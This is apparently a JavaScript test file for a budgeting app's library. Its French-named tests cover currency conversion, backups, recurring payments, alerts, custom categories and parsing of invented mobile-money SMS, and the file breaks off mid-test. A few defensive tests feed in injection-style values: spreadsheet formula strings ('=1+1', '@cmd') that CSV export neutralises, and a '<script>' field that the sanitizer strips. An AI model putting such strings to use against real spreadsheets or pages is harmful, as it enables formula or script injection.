const { test, mock } = require('node:test');
const assert = require('node:assert/strict');
const L = require('../lib.js');

const R = { CDF: 2800 };
const cfg = (over = {}) => ({ cur: 'USD', rates: R, budgets: {}, accounts: [], country: '', lang: '', ...over });
const acc = (id, cur, balance = 0) => ({ id, kind: 'bank', provider: 'X', name: id, balance, cur });
const tx = (o) => ({ id: Math.random().toString(36).slice(2), date: '2026-12-01', cat: 'other', note: '', acc: '', ...o });

test('conv : même devise, USD vers CDF, CDF vers USD', () => {
  assert.equal(L.conv(10, 'USD', 'USD', R), 10);
  assert.equal(L.conv(2, 'USD', 'CDF', R), 5600);
  assert.equal(L.conv(5600, 'CDF', 'USD', R), 2);
});

test('conv : taux manquant ou invalide donne NaN (jamais un taux inventé), sauf montant nul', () => {
  assert.ok(Number.isNaN(L.conv(1, 'USD', 'CDF', {})));
  assert.ok(Number.isNaN(L.conv(1, 'USD', 'CDF', { CDF: -5 })));
  assert.equal(L.conv(0, 'USD', 'CDF', {}), 0);
});

test('conv : le franc CFA se déduit de l\'euro (parité fixe) et inversement', () => {
  assert.ok(Math.abs(L.conv(1, 'EUR', 'XAF', { EUR: 0.9 }) - 655.957) < 1e-9);
  assert.ok(Math.abs(L.conv(655.957, 'XAF', 'EUR', { XAF: 600 }) - 1) < 1e-9);
  assert.ok(Math.abs(L.conv(100, 'USD', 'XAF', { EUR: 0.9 }) - 100 * 0.9 * 655.957) < 1e-6);
});

test('missingRates : liste les devises sans taux parmi celles des comptes', () => {
  const c = cfg({ rates: {}, accounts: [acc('a', 'USD'), acc('b', 'CDF')] });
  assert.deepEqual(L.missingRates(c), ['CDF']);
  assert.deepEqual(L.missingRates(cfg({ accounts: [acc('b', 'CDF')] })), []);
  assert.deepEqual(L.missingRates(cfg({ rates: {}, accounts: [acc('a', 'USD')] })), []);
});

test('solde : revenus, dépenses et virements dans la devise du compte', () => {
  const a = acc('a', 'USD', 500), b = acc('b', 'USD', 0);
  const txs = [
    tx({ type: 'exp', amount: 40, acc: 'a' }),
    tx({ type: 'inc', amount: 100, acc: 'a' }),
    tx({ type: 'trf', amount: 60, acc: 'a', to: 'b' }),
  ];
  assert.equal(L.balance(a, txs), 500 - 40 + 100 - 60);
  assert.equal(L.balance(b, txs), 60);
});

test('solde : virement entre devises crédite le montant reçu (amountTo)', () => {
  const usd = acc('usd', 'USD', 500), cdf = acc('cdf', 'CDF', 280000);
  const txs = [tx({ type: 'trf', amount: 100, acc: 'usd', to: 'cdf', amountTo: 275000 })];
  assert.equal(L.balance(usd, txs), 400);
  assert.equal(L.balance(cdf, txs), 555000);
});

test('solde : virement sans amountTo crédite le même montant', () => {
  const a = acc('a', 'USD', 10), b = acc('b', 'USD', 0);
  const txs = [tx({ type: 'trf', amount: 3, acc: 'a', to: 'b' })];
  assert.equal(L.balance(b, txs), 3);
});

test('solde : pas d\'erreur d\'arrondi flottant', () => {
  const a = acc('a', 'USD', 0.1);
  assert.equal(L.balance(a, [tx({ type: 'inc', amount: 0.2, acc: 'a' })]), 0.3);
});

test('totaux : convertis dans la devise d\'affichage', () => {
  const c = cfg({ accounts: [acc('u', 'USD', 400), acc('c', 'CDF', 554400)] });
  assert.equal(L.totalBalance(c, []), 598);
  const c2 = { ...c, cur: 'CDF' };
  assert.equal(L.totalBalance(c2, []), 400 * 2800 + 554400);
});

test('totaux : dépenses d\'un compte CDF converties en USD', () => {
  const c = cfg({ accounts: [acc('c', 'CDF', 0)] });
  assert.equal(L.sumConverted([tx({ type: 'exp', amount: 5600, acc: 'c' })], c), 2);
});

test('curOfAccount : compte inconnu = devise d\'affichage', () => {
  assert.equal(L.curOfAccount(cfg({ cur: 'CDF' }), 'zzz'), 'CDF');
  assert.equal(L.curOfAccount(cfg({ accounts: [acc('c', 'CDF')] }), 'c'), 'CDF');
});

test('shiftMonth : passage d\'année', () => {
  assert.equal(L.shiftMonth('2026-12', 1), '2027-01');
  assert.equal(L.shiftMonth('2026-01', -1), '2025-12');
  assert.equal(L.shiftMonth('2026-12', -5), '2026-07');
});

test('sanitizeTx : refuse les opérations invalides', () => {
  const ok = { id: 'a', type: 'exp', amount: 5, date: '2026-12-01' };
  assert.ok(L.sanitizeTx(ok));
  assert.equal(L.sanitizeTx(null), null);
  assert.equal(L.sanitizeTx({ ...ok, type: 'x' }), null);
  assert.equal(L.sanitizeTx({ ...ok, amount: 'abc' }), null);
  assert.equal(L.sanitizeTx({ ...ok, amount: -1 }), null);
  assert.equal(L.sanitizeTx({ ...ok, date: '01/12/2026' }), null);
  assert.equal(L.sanitizeTx({ ...ok, id: '' }), null);
});

test('sanitizeTx : tronque les textes et ne garde que les champs connus', () => {
  const s = L.sanitizeTx({ id: 'a', type: 'exp', amount: '5', date: '2026-12-01', note: 'x'.repeat(200), evil: '<script>' });
  assert.equal(s.note.length, 80);
  assert.equal(s.amount, 5);
  assert.equal('evil' in s, false);
});

test('sanitizeTxList : supprime les doublons d\'identifiant', () => {
  const t = { id: 'a', type: 'exp', amount: 1, date: '2026-12-01' };
  assert.equal(L.sanitizeTxList([t, t, { ...t, id: 'b' }]).length, 2);
});

test('migrate v1 : les comptes sans devise gardent la devise d\'affichage de l\'époque', () => {
  const d = L.migrate({ cfg: { cur: 'CDF', accounts: [{ id: 'a', kind: 'Banque', name: 'R', balance: 100000 }] }, tx: [] });
  assert.equal(d.cfg.accounts[0].kind, 'bank');
  assert.deepEqual(d.cfg.rates, { CDF: 2800 });
  assert.equal(d.schema, L.SCHEMA);
  assert.equal(d.cfg.accounts[0].cur, 'CDF');
});

test('migrate v1 : ancienne devise EUR retombe sur USD, valeurs manquantes complétées', () => {
  const d = L.migrate({ cfg: { cur: 'EUR', accounts: [{ id: 'a' }] }, tx: [] });
  assert.equal(d.cfg.cur, 'USD');
  assert.deepEqual(d.cfg.rates, {});
  assert.equal(d.cfg.accounts[0].cur, 'USD');
  assert.equal(d.cfg.accounts[0].balance, 0);
});

test('migrate : données vides ou absentes donnent une configuration par défaut', () => {
  for (const x of [undefined, null, {}, 'n\'importe quoi']) {
    const d = L.migrate(x);
    assert.deepEqual(d.cfg, L.defaultCfg());
    assert.deepEqual(d.tx, []);
  }
});

test('migrate : idempotente', () => {
  const once = L.migrate({ cfg: { cur: 'CDF', accounts: [{ id: 'a', balance: 5 }] }, tx: [{ id: 't', type: 'exp', amount: 1, date: '2026-12-01' }] });
  assert.deepEqual(L.migrate(once), once);
});

test('migrate : refuse des données d\'une version plus récente', () => {
  assert.throws(() => L.migrate({ schema: L.SCHEMA + 1, cfg: {}, tx: [] }), /schema-too-new/);
});

test('parseBackup : accepte l\'ancien format (v:1, sans schema)', () => {
  const old = JSON.stringify({ v: 1, exported: '2026-12-24', cfg: { cur: 'USD', rate: 2800, budgets: {}, accounts: [{ id: 'a', kind: 'Banque', name: 'R', balance: 10 }] }, tx: [{ id: 't', type: 'inc', amount: 5, date: '2026-12-24', acc: 'a', cat: 'Salaire', note: '' }] });
  const d = L.parseBackup(old);
  assert.equal(d.tx.length, 1);
  assert.equal(d.cfg.accounts[0].cur, 'USD');
  assert.equal(d.tx[0].cat, 'salary');
});

test('parseBackup : aller-retour avec makeBackup', () => {
  const c = L.sanitizeCfg({ cur: 'CDF', rates: { CDF: 2750 }, budgets: { housing: 100 }, accounts: [acc('a', 'USD', 5), acc('b', 'CDF', 9)] });
  const t = [{ id: 't', type: 'trf', amount: 1, date: '2026-12-24', acc: 'a', to: 'b', amountTo: 2750, cat: 'transfer', note: '' }];
  const d = L.parseBackup(JSON.stringify(L.makeBackup(c, t)));
  assert.deepEqual(d.cfg, c);
  assert.deepEqual(d.tx, t);
});

test('parseBackup : refuse les fichiers invalides', () => {
  for (const bad of ['', 'pas du json', '[]', '{}', '{"tx":[]}', '{"cfg":{},"tx":"x"}', 'null']) {
    assert.throws(() => L.parseBackup(bad), /invalid/, bad);
  }
});

test('parseBackup : refuse une sauvegarde plus récente que l\'application', () => {
  assert.throws(() => L.parseBackup(JSON.stringify({ schema: 99, cfg: {}, tx: [] })), /schema-too-new/);
});

test('breakdown : dépenses par catégorie, converties, triées, avec parts', () => {
  const c = cfg({ accounts: [acc('u', 'USD'), acc('c', 'CDF')] });
  const txs = [
    tx({ type: 'exp', amount: 30, acc: 'u', cat: 'food' }),
    tx({ type: 'exp', amount: 5600, acc: 'c', cat: 'food' }),        // 2 $
    tx({ type: 'exp', amount: 8, acc: 'u', cat: 'transport' }),
    tx({ type: 'inc', amount: 999, acc: 'u', cat: 'salary' }),       // ignoré
    tx({ type: 'exp', amount: 50, acc: 'u', cat: 'food', date: '2026-10-01' }), // hors période
  ];
  const b = L.breakdown(txs, c, ['2026-12'], 'cat');
  assert.deepEqual(b.rows.map(r => [r.key, r.amount]), [['food', 32], ['transport', 8]]);
  assert.equal(b.total, 40);
  assert.equal(b.rows[0].pct, 0.8);
  const byAcc = L.breakdown(txs, c, ['2026-12'], 'acc');
  assert.deepEqual(byAcc.rows.map(r => [r.key, r.amount]), [['u', 38], ['c', 2]]);
});

test('breakdown : une dépense sans taux de change est comptée à part, pas inventée', () => {
  const c = cfg({ rates: {}, accounts: [acc('c', 'CDF')] });
  const b = L.breakdown([tx({ type: 'exp', amount: 100, acc: 'c', cat: 'food' })], c, ['2026-12'], 'cat');
  assert.equal(b.missing, 1);
  assert.equal(b.total, 0);
});

test('monthsBack : n mois jusqu\'au mois donné, passage d\'année', () => {
  assert.deepEqual(L.monthsBack('2027-02', 4), ['2026-11', '2026-12', '2027-01', '2027-02']);
  assert.deepEqual(L.monthsBack('2026-12', 1), ['2026-12']);
});

test('toCsv : échappe les guillemets et neutralise les formules', () => {
  assert.equal(L.csvCell('a,b'), '"a,b"');
  assert.equal(L.csvCell('dit "oui"'), '"dit ""oui"""');
  assert.equal(L.csvCell('=1+1'), "'=1+1");
  assert.equal(L.csvCell('@cmd'), "'@cmd");
  assert.equal(L.csvCell(-5), '-5');
  assert.equal(L.toCsv([['a', 1], ['b', 'x\ny']]), 'a,1\r\nb,"x\ny"');
});

test('profil et première utilisation : valeurs par défaut, validation de la date de naissance', () => {
  const d = L.defaultCfg();
  assert.deepEqual(d.profile, { name: '', birth: '' });
  assert.equal(d.onboarded, false);
  const c = L.sanitizeCfg({ profile: { name: '  Marie   Ngoy  ', birth: '1990-05-17' }, onboarded: true });
  assert.deepEqual(c.profile, { name: 'Marie Ngoy', birth: '1990-05-17' });
  assert.equal(c.onboarded, true);
  assert.equal(L.sanitizeCfg({ profile: { birth: '2999-01-01' } }).profile.birth, '');
  assert.equal(L.sanitizeCfg({ profile: { birth: '1800-01-01' } }).profile.birth, '');
  assert.equal(L.sanitizeCfg({ profile: { birth: 'hier' } }).profile.birth, '');
  assert.equal(L.sanitizeCfg({ onboarded: 'oui' }).onboarded, false);
  assert.equal(L.sanitizeCfg({ profile: { name: 'x'.repeat(200) } }).profile.name.length, 60);
});

test('migration : les anciens utilisateurs (avec données) ne repassent pas par l\'assistant', () => {
  assert.equal(L.migrate({ cfg: { accounts: [{ id: 'a', balance: 1 }] }, tx: [] }).cfg.onboarded, true);
  assert.equal(L.migrate({ cfg: {}, tx: [{ id: 't', type: 'exp', amount: 1, date: '2026-12-01' }] }).cfg.onboarded, true);
  assert.equal(L.migrate({}).cfg.onboarded, false);
});

test('catégories personnelles : normalisées, sans doublon, sans collision avec les catégories prédéfinies', () => {
  const c = L.sanitizeCfg({ customCats: ['  Coiffure ', 'coiffure', 'food', 'Transfer', '', 'Tontine  du  quartier', 5] });
  assert.deepEqual(c.customCats, ['Coiffure', 'Tontine du quartier', '5']);
  assert.equal(L.normCat('x'.repeat(100)).length, 40);
});

test('autre source de revenus : type de compte valide, cumuls par devise et par type', () => {
  const c = L.sanitizeCfg({ cur: 'USD', rates: { CDF: 2800 }, accounts: [
    { id: 'a', kind: 'bank', name: 'R', balance: 100, cur: 'USD' },
    { id: 'b', kind: 'mobile', name: 'M', balance: 280000, cur: 'CDF' },
    { id: 'c', kind: 'cash', name: 'E', balance: 50, cur: 'USD' },
    { id: 'd', kind: 'other', name: 'Loyers', balance: 28000, cur: 'CDF' },
  ] });
  assert.equal(c.accounts[3].kind, 'other');
  assert.deepEqual(L.currencyTotals(c, []), { USD: 150, CDF: 308000 });
  const k = L.balanceByKind(c, []);
  assert.deepEqual(k.rows.map(r => [r.kind, r.amount]), [['bank', 100], ['mobile', 100], ['cash', 50], ['other', 10]]);
  assert.equal(k.total, 260);
  assert.equal(L.totalBalance(c, []), 260);
  assert.equal(L.balanceByKind({ ...c, rates: {} }, []).missing, 2);
});

/* ---------- Phase 4 : opérations récurrentes, alertes, import de SMS ---------- */
const rule = (o = {}) => ({ id: 'r1', type: 'exp', amount: 300, freq: 'monthly', start: '2026-10-31', end: '', lastRun: '', acc: 'a', cat: 'housing', note: 'Loyer', ...o });

test('récurrence mensuelle : le 31 devient le dernier jour des mois courts', () => {
  const ds = L.occurrencesBetween(rule(), '', '2027-02-28', 10);
  assert.deepEqual(ds, ['2026-10-31', '2026-11-30', '2026-12-31', '2027-01-31', '2027-02-28']);
});

test('récurrence hebdomadaire et date de fin', () => {
  const r = rule({ freq: 'weekly', start: '2026-12-01', end: '2026-12-20' });
  assert.deepEqual(L.occurrencesBetween(r, '', '2027-01-31', 10), ['2026-12-01', '2026-12-08', '2026-12-15']);
});

test('dueTransactions : rattrape les échéances manquées, sans doublon, et avance lastRun', () => {
  const c = cfg({ accounts: [acc('a', 'USD', 1000)], recurring: [rule({ start: '2026-10-05' })] });
  const r1 = L.dueTransactions(c, [], '2026-12-24');
  assert.deepEqual(r1.tx.map(t => t.date), ['2026-10-05', '2026-11-05', '2026-12-05']);
  assert.equal(r1.tx[0].id, 'r-r1-2026-10-05');
  assert.equal(r1.recurring[0].lastRun, '2026-12-05');
  assert.equal(r1.changed, true);
  // deuxième passage : rien de nouveau
  const c2 = { ...c, recurring: r1.recurring };
  const r2 = L.dueTransactions(c2, r1.tx, '2026-12-24');
  assert.equal(r2.tx.length, 0);
  assert.equal(r2.changed, false);
  // lastRun perdu (restauration) : les identifiants déterministes évitent les doublons
  const r3 = L.dueTransactions(c, r1.tx, '2026-12-24');
  assert.equal(r3.tx.length, 0);
  // échéance suivante
  assert.deepEqual(L.dueTransactions(c2, r1.tx, '2027-01-06').tx.map(t => t.date), ['2027-01-05']);
});

test('dueTransactions : ignore une règle dont le compte a été supprimé', () => {
  const c = cfg({ accounts: [], recurring: [rule()] });
  assert.equal(L.dueTransactions(c, [], '2026-12-24').tx.length, 0);
});

test('dueTransactions : plus de 24 échéances manquées => rien n\'est créé sans confirmation (changé : plus de plafond silencieux de 60)', () => {
  const c = cfg({ accounts: [acc('a', 'USD')], recurring: [rule({ freq: 'weekly', start: '2020-01-01' })] });
  const r = L.dueTransactions(c, [], '2026-12-24');
  assert.equal(r.tx.length, 0);
  assert.equal(r.changed, false);
  assert.equal(r.pending.length, 1);
  assert.equal(r.pending[0].count, 365);
  const ok = L.dueTransactions(c, [], '2026-12-24', { confirm: [c.recurring[0].id] });
  assert.equal(ok.tx.length, 365);   // confirmé : toutes les échéances, pas de plafond caché
  assert.equal(L.dueTransactions({ ...c, recurring: ok.recurring }, ok.tx, '2026-12-24').tx.length, 0);
});

test('upcoming : échéances des 30 prochains jours, triées', () => {
  const c = cfg({ accounts: [acc('a', 'USD')], recurring: [rule({ start: '2026-01-05', lastRun: '2026-12-05' }), rule({ id: 'r2', freq: 'weekly', start: '2026-12-01', lastRun: '2026-12-22', note: 'Marché' })] });
  const u = L.upcoming(c, '2026-12-24', 30);
  assert.equal(u[0].date, '2026-12-29');
  assert.ok(u.some(x => x.rule.id === 'r1' && x.date === '2027-01-05'));
  assert.deepEqual(u.map(x => x.date), [...u.map(x => x.date)].sort());
});

test('sanitizeRecurring : rejette les règles invalides', () => {
  const ok = rule();
  const l = L.sanitizeRecurring([ok, { ...ok, id: 'x', amount: 0 }, { ...ok, id: 'y', freq: 'daily' }, { ...ok, id: 'z', start: 'hier' }, { ...ok, id: 'w', type: 'trf' }, { ...ok }, 'n\'importe quoi']);
  assert.equal(l.length, 1);
  assert.equal(l[0].id, 'r1');
});

test('migration v3 -> v4 : ajoute les récurrences sans toucher au reste', () => {
  const d = L.migrate({ schema: 3, cfg: { cur: 'USD', rates: {}, budgets: {}, accounts: [{ id: 'a', kind: 'bank', name: 'R', balance: 5, cur: 'USD' }], country: 'CD', lang: 'fr', profile: { name: 'Ana', birth: '1990-01-01' }, onboarded: true, customCats: [] }, tx: [] });
  assert.equal(d.schema, 4);
  assert.deepEqual(d.cfg.recurring, []);
  assert.equal(d.cfg.profile.name, 'Ana');
  assert.equal(d.cfg.accounts[0].balance, 5);
});

test('alerts : budget à 80 % ou dépassé, solde bas, triés par gravité', () => {
  const c = cfg({ budgets: { food: 100, transport: 50, health: 100 }, accounts: [{ ...acc('a', 'USD', 20), alertBelow: 30 }] });
  const t = [tx({ type: 'exp', amount: 120, acc: 'a', cat: 'food' }), tx({ type: 'exp', amount: 45, acc: 'a', cat: 'transport' }), tx({ type: 'exp', amount: 10, acc: 'a', cat: 'health' })];
  const a = L.alerts(c, t, '2026-12');
  assert.deepEqual(a.map(x => x.kind + ':' + (x.cat || x.name)), ['over:food', 'low:a', 'warn:transport']);
  assert.deepEqual(L.alerts(c, t, '2026-11').filter(x => x.kind !== 'low'), []);
});

test('sanitizeCfg : seuil d\'alerte conservé seulement s\'il est valide', () => {
  const c = L.sanitizeCfg({ accounts: [{ id: 'a', alertBelow: '25' }, { id: 'b', alertBelow: -3 }, { id: 'c', alertBelow: 'x' }, { id: 'd' }] });
  assert.equal(c.accounts[0].alertBelow, 25);
  assert.equal('alertBelow' in c.accounts[1], false);
  assert.equal('alertBelow' in c.accounts[2], false);
  assert.equal('alertBelow' in c.accounts[3], false);
});

/* Les textes ci-dessous sont des exemples inventés pour tester la lecture tolérante : ce ne sont pas des messages officiels d'opérateurs. */
test('parseSms : reçu en dollars, date et référence, le solde n\'est pas pris pour le montant', () => {
  const r = L.parseSms('You have received USD 25.50 from John Doe on 12/12/2026. New balance: USD 130.00. Ref: AB12CD34');
  assert.deepEqual(r, { ok: true, type: 'inc', amount: 25.5, cur: 'USD', date: '2026-12-12', note: 'John Doe · réf. AB12CD34' });
});

test('parseSms : envoi en francs congolais, frais et solde ignorés', () => {
  const r = L.parseSms('Vous avez envoyé 5 000 CDF à Marie Ngoy. Frais: 100 CDF. Solde: 45 000 CDF');
  assert.equal(r.type, 'exp'); assert.equal(r.amount, 5000); assert.equal(r.cur, 'CDF'); assert.equal(r.note, 'Marie Ngoy');
});

test('parseSms : formats de montants (symbole $, FCFA, séparateurs)', () => {
  assert.deepEqual([L.parseSms('Retrait de 20$ effectué').amount, L.parseSms('Retrait de 20$ effectué').cur], [20, 'USD']);
  const f = L.parseSms('Paiement de 1.250,50 FCFA');
  assert.deepEqual([f.amount, f.cur, f.type], [1250.5, 'XAF', 'exp']);
  assert.equal(L.parseSms('Payment of 1,250.50 USD').amount, 1250.5);
  assert.equal(L.parseSms('Dépôt de 150 000 FC').amount, 150000);
});

test('parseSms : sans montant ni devise, ou sens inconnu', () => {
  assert.equal(L.parseSms('Bonjour, votre code est 123456').ok, false);
  assert.equal(L.parseSms('').ok, false);
  assert.equal(L.parseSms(null).ok, false);
  const r = L.parseSms('Opération de 10 USD effectuée');
  assert.equal(r.ok, true); assert.equal(r.type, null);
});

test('parseSms : date future ou invalide ignorée', () => {
  assert.equal(L.parseSms('Reçu 5 USD le 31/02/2026').date, '');
  assert.equal(L.parseSms('Reçu 5 USD le 01/01/2999').date, '');
});

/* ---------- Catégories personnalisées : renommer / supprimer ---------- */
const catFix = () => ({
  cfg: cfg({ customCats: ['Coiffure', 'Tontine'], budgets: { food: 50, Coiffure: 20, Tontine: 10 }, recurring: [{ id: 'r1', type: 'exp', amount: 5, freq: 'monthly', start: '2026-01-01', end: '', lastRun: '', acc: 'a', cat: 'Coiffure', note: '' }, { id: 'r2', type: 'exp', amount: 5, freq: 'monthly', start: '2026-01-01', end: '', lastRun: '', acc: 'a', cat: 'food', note: '' }] }),
  txs: [tx({ id: 't1', type: 'exp', amount: 3, cat: 'Coiffure' }), tx({ id: 't2', type: 'exp', amount: 4, cat: 'Coiffure' }), tx({ id: 't3', type: 'exp', amount: 9, cat: 'food' }), tx({ id: 't4', type: 'inc', amount: 9, cat: 'salary' })],
});
const errOf = f => { try { f(); } catch (e) { return e.message; } return null; };

test('renameCustomCat : met à jour liste, budget, opérations et récurrences', () => {
  const { cfg: c, txs } = catFix();
  const r = L.renameCustomCat(c, txs, 'Coiffure', '  Salon   de coiffure ');
  assert.equal(r.name, 'Salon de coiffure');
  assert.deepEqual(r.cfg.customCats, ['Salon de coiffure', 'Tontine']);
  assert.deepEqual(r.cfg.budgets, { food: 50, Tontine: 10, 'Salon de coiffure': 20 });
  assert.deepEqual(r.txs.map(t => t.cat), ['Salon de coiffure', 'Salon de coiffure', 'food', 'salary']);
  assert.deepEqual(r.cfg.recurring.map(x => x.cat), ['Salon de coiffure', 'food']);
  // les alertes de budget suivent le nouveau nom
  const al = L.alerts({ ...r.cfg, budgets: { 'Salon de coiffure': 5 } }, r.txs.map(t => ({ ...t, acc: 'a' })), '2026-12');
  assert.equal(al[0].cat, 'Salon de coiffure');
});

test('renameCustomCat : n\'altère pas ses arguments', () => {
  const { cfg: c, txs } = catFix();
  const before = JSON.stringify([c, txs]);
  L.renameCustomCat(c, txs, 'Coiffure', 'Salon');
  L.deleteCustomCat(c, txs, 'Coiffure');
  assert.equal(JSON.stringify([c, txs]), before);
});

test('renameCustomCat : refus (vide, réservé, doublon insensible à la casse, inconnu)', () => {
  const { cfg: c, txs } = catFix();
  assert.equal(errOf(() => L.renameCustomCat(c, txs, 'Coiffure', '   ')), 'cat-empty');
  assert.equal(errOf(() => L.renameCustomCat(c, txs, 'Coiffure', 'food')), 'cat-reserved');
  assert.equal(errOf(() => L.renameCustomCat(c, txs, 'Coiffure', 'TRANSFER')), 'cat-reserved');
  assert.equal(errOf(() => L.renameCustomCat(c, txs, 'Coiffure', 'Alimentation', ['alimentation'])), 'cat-reserved');
  assert.equal(errOf(() => L.renameCustomCat(c, txs, 'Coiffure', 'tontine')), 'cat-duplicate');
  assert.equal(errOf(() => L.renameCustomCat(c, txs, 'Inconnue', 'X')), 'cat-unknown');
  assert.equal(errOf(() => L.renameCustomCat(c, txs, 'food', 'X')), 'cat-unknown');   // prédéfinie : non renommable
});

test('renameCustomCat : changer seulement la casse est permis ; nom tronqué à 40 caractères', () => {
  const { cfg: c, txs } = catFix();
  const r = L.renameCustomCat(c, txs, 'Coiffure', 'COIFFURE');
  assert.deepEqual(r.cfg.customCats, ['COIFFURE', 'Tontine']);
  assert.equal(r.cfg.budgets.COIFFURE, 20);
  assert.equal(r.cfg.budgets.Coiffure, undefined);
  assert.equal(L.renameCustomCat(c, txs, 'Coiffure', 'x'.repeat(60)).name.length, 40);
  const same = L.renameCustomCat(c, txs, 'Coiffure', 'Coiffure');
  assert.deepEqual(same.cfg.budgets, c.budgets);
});

test('renameCustomCat : catégorie inutilisée, sans budget', () => {
  const c = cfg({ customCats: ['Vide'] });
  const r = L.renameCustomCat(c, [], 'Vide', 'Autre chose');
  assert.deepEqual(r.cfg.customCats, ['Autre chose']);
  assert.deepEqual(r.cfg.budgets, {});
});

test('deleteCustomCat : opérations et récurrences passent dans « other », budget supprimé', () => {
  const { cfg: c, txs } = catFix();
  const r = L.deleteCustomCat(c, txs, 'Coiffure');
  assert.equal(r.moved, 2); assert.equal(r.movedRecurring, 1);
  assert.deepEqual(r.cfg.customCats, ['Tontine']);
  assert.deepEqual(r.cfg.budgets, { food: 50, Tontine: 10 });
  assert.deepEqual(r.txs.map(t => t.cat), ['other', 'other', 'food', 'salary']);
  assert.deepEqual(r.cfg.recurring.map(x => x.cat), ['other', 'food']);
});

test('deleteCustomCat : catégorie inutilisée, inconnue ou prédéfinie', () => {
  const { cfg: c, txs } = catFix();
  const r = L.deleteCustomCat(c, txs, 'Tontine');
  assert.equal(r.moved, 0);
  assert.equal(r.txs.length, txs.length);
  assert.equal(errOf(() => L.deleteCustomCat(c, txs, 'food')), 'cat-unknown');
  assert.equal(errOf(() => L.deleteCustomCat(c, txs, 'Nope')), 'cat-unknown');
});

test('catUsage : compte opérations, récurrences et budget', () => {
  const { cfg: c, txs } = catFix();
  assert.deepEqual(L.catUsage(c, txs, 'Coiffure'), { tx: 2, recurring: 1, budget: true });
  assert.deepEqual(L.catUsage(c, txs, 'Zzz'), { tx: 0, recurring: 0, budget: false });
});

test('le résultat d\'un renommage reste valide après sanitizeCfg', () => {
  const { cfg: c, txs } = catFix();
  const r = L.renameCustomCat(c, txs, 'Coiffure', 'Salon');
  const s = L.sanitizeCfg(r.cfg);
  assert.deepEqual(s.customCats, ['Salon', 'Tontine']);
  assert.equal(s.budgets.Salon, 20);
  assert.equal(s.recurring[0].cat, 'Salon');
});

/* ---------- Exactitude : dates locales, centimes, SMS, CSV ---------- */

test('localIso : jour LOCAL (Afrique centrale), pas le jour UTC, entre 00:00 et 02:00', () => {
  const old = process.env.TZ;
  try {
    process.env.TZ = 'Africa/Lubumbashi';   // UTC+2
    const d = new Date('2026-03-01T22:30:00Z');   // 00:30 le 2 mars à Lubumbashi
    assert.equal(d.toISOString().slice(0, 10), '2026-03-01');   // c'est le piège
    assert.equal(L.localIso(d), '2026-03-02');
    assert.equal(L.localIso(d).slice(0, 7), '2026-03');
    assert.equal(L.localIso(new Date('2026-12-31T23:30:00Z')), '2027-01-01');
    process.env.TZ = 'Africa/Kinshasa';   // UTC+1
    assert.equal(L.localIso(new Date('2026-03-01T23:10:00Z')), '2026-03-02');
    assert.equal(L.localIso(new Date('2026-03-01T22:59:00Z')), '2026-03-01');
  } finally { if (old === undefined) delete process.env.TZ; else process.env.TZ = old; }
});

test('sanitizeCfg : la date de naissance « aujourd\'hui » est acceptée à 00:30 locale (jour local, pas UTC)', () => {
  const old = process.env.TZ;
  mock.timers.enable({ apis: ['Date'], now: new Date('2026-03-01T22:30:00Z') });
  try {
    process.env.TZ = 'Africa/Lubumbashi';
    assert.equal(L.sanitizeCfg({ profile: { birth: '2026-03-02' } }).profile.birth, '2026-03-02');
    assert.equal(L.sanitizeCfg({ profile: { birth: '2026-03-03' } }).profile.birth, '');
  } finally { mock.timers.reset(); if (old === undefined) delete process.env.TZ; else process.env.TZ = old; }
});

test('alertes : comparaison en centimes entiers (0,1 × 3 sur un budget de 0,3 n\'est pas un dépassement)', () => {
  const cfg = L.sanitizeCfg({ cur: 'USD', budgets: { food: 0.3 }, accounts: [{ id: 'a', cur: 'USD', balance: 0 }] });
  const mk = (n, a) => Array.from({ length: n }, (_, i) => ({ id: 't' + i, type: 'exp', amount: a, date: '2026-03-05', acc: 'a', cat: 'food' }));
  const r = L.alerts(cfg, mk(3, 0.1), '2026-03');
  assert.deepEqual(r.map(x => x.kind), ['warn']);   // 100 % atteint, pas dépassé
  assert.equal(L.alerts(cfg, mk(4, 0.1), '2026-03')[0].kind, 'over');
});

test('alertes : 8 sur un budget de 10 (80 × 0,1) déclenche bien l\'alerte 80 %', () => {
  const cfg = L.sanitizeCfg({ cur: 'USD', budgets: { food: 10 }, accounts: [{ id: 'a', cur: 'USD', balance: 0 }] });
  const tx = Array.from({ length: 80 }, (_, i) => ({ id: 't' + i, type: 'exp', amount: 0.1, date: '2026-03-05', acc: 'a', cat: 'food' }));
  assert.deepEqual(L.alerts(cfg, tx, '2026-03').map(x => x.kind), ['warn']);
  assert.equal(L.budgetState(7.99, 10).kind, '');
  assert.equal(L.budgetState(8, 10).kind, 'warn');
  assert.equal(L.budgetState(10, 10).kind, 'warn');
  assert.equal(L.budgetState(10.01, 10).kind, 'over');
});

test('répartition : les lignes arrondies s\'additionnent exactement au total affiché', () => {
  const cfg = L.sanitizeCfg({ cur: 'USD', accounts: [{ id: 'a', cur: 'USD', balance: 0 }] });
  const tx = [['food', 33.335], ['health', 33.335], ['leisure', 33.33]].map(([cat, amount], i) => ({ id: 't' + i, type: 'exp', amount, date: '2026-03-05', acc: 'a', cat }));
  const b = L.breakdown(tx, cfg, ['2026-03'], 'cat');
  const sum = Math.round(b.rows.reduce((s, r) => s + r.amount * 100, 0));
  assert.equal(sum, Math.round(b.total * 100));
  const t3 = [1, 2, 3].map(i => ({ id: 'u' + i, type: 'exp', amount: 33.333333, date: '2026-03-05', acc: 'a', cat: ['food', 'health', 'leisure'][i - 1] }));
  const b3 = L.breakdown(t3, cfg, ['2026-03'], 'cat');
  assert.equal(Math.round(b3.rows.reduce((s, r) => s + r.amount * 100, 0)), Math.round(b3.total * 100));
  assert.equal(b3.total, 100);
});

test('parseSms : sens d\'après le mot-clé proche du montant (reçu prioritaire sur transfert / paiement)', () => {
  const t = s => { const r = L.parseSms(s); return [r.type, r.amount, r.cur]; };
  assert.deepEqual(t('Transfert reçu : 5000 FC de Marie'), ['inc', 5000, 'CDF']);
  assert.deepEqual(t('Paiement reçu 15$'), ['inc', 15, 'USD']);
  assert.deepEqual(t('Solde disponible : 500 USD. Vous avez reçu 20 USD de Paul.'), ['inc', 20, 'USD']);
  assert.deepEqual(t('Your available balance is 500 USD. You sent 20 USD to Anna.'), ['exp', 20, 'USD']);
  assert.deepEqual(t('Vous avez payé 30 USD à Boutique Soleil. Nouveau solde: 120 USD'), ['exp', 30, 'USD']);
  assert.deepEqual(t('Compte crédité de 1.250,50 FCFA par Jean'), ['inc', 1250.5, 'XAF']);
  assert.deepEqual(t('Votre compte a été débité de 7 500 FCFA. Nouveau solde : 92 500 FCFA'), ['exp', 7500, 'XAF']);
